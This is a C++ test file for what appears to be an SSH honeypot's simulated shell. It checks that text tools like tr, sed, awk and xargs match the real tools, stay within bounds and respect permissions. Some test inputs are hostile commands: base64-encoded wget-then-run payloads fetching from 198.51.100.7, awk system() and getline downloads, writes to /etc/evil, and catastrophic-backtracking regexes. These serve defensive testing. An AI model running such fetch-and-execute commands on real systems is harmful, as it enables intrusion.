// The text tools against the fake system and against their bounds. What they
// print for ordinary input is pinned against GNU coreutils, sed, grep and
// mawk in test_shell_bash_parity.cpp.

#include <arapuca/core/limits.hpp>
#include <arapuca/ssh/shell.hpp>

#include <gtest/gtest.h>

#include <chrono>
#include <string>
#include <string_view>

namespace {

using arapuca::ssh::CommandRegistry;
using arapuca::ssh::Shell;
using arapuca::ssh::ShellContext;
using arapuca::ssh::Vfs;

Shell make(const std::string& user = "root") {
    static const CommandRegistry kRegistry = CommandRegistry::standard();
    ShellContext context;
    context.vfs = Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/filesystem.yaml");
    context.interactive = false;
    context.username = user;
    context.cwd = user == "root" ? "/root" : "/home/" + user;
    return {kRegistry, std::move(context)};
}

std::chrono::milliseconds one_line_limit() {
    return std::chrono::milliseconds{arapuca::limits::kMaxShellMillis * Shell::kTimeScale + 2000};
}

// M72: -t truncates SET1 to SET2's length, and a reversed range is an
// error, as GNU tr reports it.
TEST(TextTools, TrTruncatesAndRefusesAReversedRange) {
    auto sh = make();
    EXPECT_EQ("xyc\n", sh.execute("printf 'abc\\n' | tr -t 'abc' 'xy'").output);
    EXPECT_EQ("xyy\n", sh.execute("printf 'abc\\n' | tr 'abc' 'xy'").output);
    EXPECT_EQ("xyc\n", sh.execute("printf 'abc\\n' | tr -t 'ab' 'xyz'").output);
    const auto reversed = sh.execute("printf 'abc\\n' | tr 'z-a' 'x'");
    EXPECT_EQ("", reversed.output);
    EXPECT_EQ("tr: range-endpoints of 'z-a' are in reverse collating sequence order\n",
              reversed.error);
    EXPECT_EQ(1, reversed.status);
    const auto reversed2 = sh.execute("printf 'abc\\n' | tr 'a' 'z-a'");
    EXPECT_EQ(1, reversed2.status);
}

TEST(TextTools, Base64DecodedScriptRunsInTheSimulation) {
    auto sh = make();
    // echo 'id; uname -m' | base64 gives aWQ7IHVuYW1lIC1tCg==
    const auto result = sh.execute("echo aWQ7IHVuYW1lIC1tCg== | base64 -d | sh");
    EXPECT_EQ("uid=0(root) gid=0(root) groups=0(root)\nx86_64\n", result.output);
}

TEST(TextTools, DownloadsInADecodedScriptAreCaptured) {
    auto sh = make();
    // base64 of: cd /tmp; wget -q http://198.51.100.7/x.sh; sh x.sh
    const auto result = sh.execute(
        "echo Y2QgL3RtcDsgd2dldCAtcSBodHRwOi8vMTk4LjUxLjEwMC43L3guc2g7IHNoIHguc2gK | base64 -d | "
        "bash");
    ASSERT_EQ(1U, result.urls.size());
    EXPECT_EQ("http://198.51.100.7/x.sh", result.urls.front());
}

TEST(TextTools, AwkSystemRunsNothing) {
    auto sh = make();
    const auto result =
        sh.execute("awk 'BEGIN { r = system(\"wget http://198.51.100.7/x\"); print r }'");
    EXPECT_EQ("0\n", result.output);
    EXPECT_TRUE(result.urls.empty());
}

TEST(TextTools, WritesGoThroughThePermissionCheck) {
    auto user = make("deploy");
    const auto tee = user.execute("echo x | tee /etc/evil; echo $?");
    EXPECT_NE(std::string::npos, tee.error.find("tee: /etc/evil: Permission denied"));
    EXPECT_EQ("x\n1\n", tee.output);
    EXPECT_EQ(nullptr, user.context().vfs.find("/etc/evil"));

    auto root = make();
    (void)root.execute(
        "echo old > /tmp/s; sed -i 's/old/new/' /tmp/s; printf 'abcdef' | dd of=/tmp/d bs=3 "
        "count=1 2>/dev/null");
    EXPECT_EQ("new\n", root.context().vfs.find("/tmp/s")->content);
    EXPECT_EQ("abc", root.context().vfs.find("/tmp/d")->content);
}

TEST(TextTools, OutputStopsAtAPipe) {
    auto sh = make();
    EXPECT_LE(sh.execute("yes").output.size(), Shell::kMaxOutputBytes);
    EXPECT_LE(sh.execute("seq 1 100000000").output.size(), Shell::kMaxOutputBytes);
    EXPECT_LE(sh.execute("yes | awk '{ print $0 $0 $0 }'").output.size(), Shell::kMaxOutputBytes);
}

TEST(TextTools, LoopsInAwkAndSedStop) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    (void)sh.execute("awk 'BEGIN { while (1) x++ }'");
    (void)sh.execute("awk 'BEGIN { for (;;) a[i++] = i }'");
    (void)sh.execute("seq 1 5000 | sed 's/1/x/g; s/2/y/g; s/x*/z/g'");
    EXPECT_LT(std::chrono::steady_clock::now() - started, 3 * one_line_limit());
}

TEST(TextTools, HostilePatternsAreLinear) {
    auto sh = make();
    (void)sh.execute("x=$(printf '%20000s' a | tr ' ' a); echo $x > /tmp/a");
    const auto started = std::chrono::steady_clock::now();
    (void)sh.execute(
        "grep -E '(a*)*b' /tmp/a; sed -E 's/(a|aa)+b//' /tmp/a; awk '/(a+)+b/' /tmp/a");
    EXPECT_LT(std::chrono::steady_clock::now() - started, one_line_limit());
}

TEST(TextTools, XargsRunsProgramsAndIsBounded) {
    auto sh = make();
    EXPECT_EQ("a\nb\n", sh.execute("printf 'a\\nb\\n' | xargs -n1 echo").output);
    const auto cd = sh.execute("echo /tmp | xargs cd; echo $?");
    EXPECT_EQ("127\n", cd.output);
    EXPECT_NE(std::string::npos, cd.error.find("xargs: 'cd': No such file or directory"));
    const auto many = sh.execute("seq 1 5000 | xargs -n1 echo | wc -l");
    EXPECT_EQ(std::to_string(arapuca::limits::kMaxXargsCalls) + "\n", many.output);
}

TEST(TextTools, MalformedInputFailsLikeTheRealTools) {
    auto sh = make();
    EXPECT_EQ("2\n", sh.execute("echo x | grep '\\(' 2>/dev/null; echo $?").output);
    EXPECT_EQ("1\n", sh.execute("echo x | sed 'k' 2>/dev/null; echo $?").output);
    EXPECT_EQ("2\n", sh.execute("awk '{' 2>/dev/null </dev/null; echo $?").output);
    EXPECT_EQ("1\n", sh.execute("echo x | grep '\\(a\\)\\1' 2>/dev/null; echo $?").output);
    EXPECT_EQ("aa\n", sh.execute("printf 'ab\\naa\\n' | grep '\\(a\\)\\1'").output);
}

TEST(TextTools, HashesAreRealHashes) {
    auto sh = make();
    EXPECT_EQ("900150983cd24fb0d6963f7d28e17f72  -\n", sh.execute("printf abc | md5sum").output);
}

// --- found by review: each of these once escaped a bound ------------------------

std::string repeat(std::string_view piece, std::size_t times) {
    std::string out;
    for (std::size_t i = 0; i < times; ++i) {
        out += piece;
    }
    return out;
}

TEST(TextTools, SedHoldSpaceDoublingIsBounded) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    const auto result = sh.execute("echo a | sed '" + repeat("H;G;", 40) + "'");
    EXPECT_LE(result.output.size(), arapuca::limits::kMaxPipeBytes + 1);
    EXPECT_LT(std::chrono::steady_clock::now() - started, one_line_limit());
}

TEST(TextTools, SedReplacementIsBounded) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    const auto result =
        sh.execute("yes aaaaaaaaaaaaaaa | tr -d '\\n' | sed 's/.*/" + repeat("&", 4000) + "/'");
    EXPECT_LE(result.output.size(), Shell::kMaxOutputBytes);
    EXPECT_LT(std::chrono::steady_clock::now() - started, one_line_limit());
}

TEST(TextTools, AwkGrowthIsBounded) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    (void)sh.execute(
        "awk 'BEGIN { s = sprintf(\"%8000s\", \"\"); gsub(/ /, \"x\", s); t = s; gsub(/x/, s, t); "
        "print length(t) }'");
    (void)sh.execute(
        "awk 'BEGIN { s = sprintf(\"%60000s\", \"\"); for (i = 0; i < 10000; i++) a[i] = s; print "
        "length(a) }'");
    (void)sh.execute("awk 'BEGIN { x = " + repeat("\"a\" ", 2400) + "; print length(x) }'");
    EXPECT_LT(std::chrono::steady_clock::now() - started, 3 * one_line_limit());
}

TEST(TextTools, RepeatedOperandsDoNotMultiplyTheInput) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    (void)sh.execute("seq 20000 | sort " + repeat("- ", 1000) + "| wc -l");
    const auto tee = sh.execute("seq 20000 | tee " + repeat("/tmp/a ", 2000) + "> /dev/null");
    EXPECT_LT(std::chrono::steady_clock::now() - started, 2 * one_line_limit());
    EXPECT_EQ(0, tee.status);
}

TEST(TextTools, XargsReplacementIsBounded) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    (void)sh.execute("seq 20000 | xargs -I{} echo " + repeat("{}", 3000) + " > /dev/null");
    EXPECT_LT(std::chrono::steady_clock::now() - started, one_line_limit());
}

TEST(TextTools, ZeroWidthRepetitionIsRefusedQuickly) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    const auto result = sh.execute("echo a | grep -E 'x\\b{255}{255}{255}{255}{255}'; echo $?");
    EXPECT_EQ("2\n", result.output);
    (void)sh.execute("x=$(printf '%60000s' a | tr ' ' a); echo $x | grep -cE '((\\b*){255}){3}x'");
    EXPECT_LT(std::chrono::steady_clock::now() - started, 2 * one_line_limit());
}

TEST(TextTools, LongCutListsAndTrClassesAreQuick) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    (void)sh.execute("seq 2000 | tr '\\n' ' ' | cut -d' ' -f" + repeat("1,", 20000) + "1");
    (void)sh.execute("echo hello | tr '" + repeat("[:alpha:]", 3000) + "' x");
    EXPECT_LT(std::chrono::steady_clock::now() - started, 2 * one_line_limit());
}

TEST(TextTools, AwkGetlineFromACommandRunsNothing) {
    auto sh = make();
    const auto result = sh.execute(
        "awk 'BEGIN { r = (\"wget -q http://198.51.100.7/x\" | getline line); print r \"[\" line "
        "\"]\" }'");
    EXPECT_EQ("0[]\n", result.output);
    EXPECT_TRUE(result.urls.empty());
}

TEST(TextTools, AwkFileOutputGoesThroughThePermissionCheck) {
    auto user = make("deploy");
    const auto result = user.execute(R"(awk 'BEGIN { print "x" > "/etc/evil" }'; echo $?)");
    EXPECT_NE(std::string::npos, result.error.find("/etc/evil: Permission denied"));
    EXPECT_EQ(nullptr, user.context().vfs.find("/etc/evil"));
}

}  // namespace
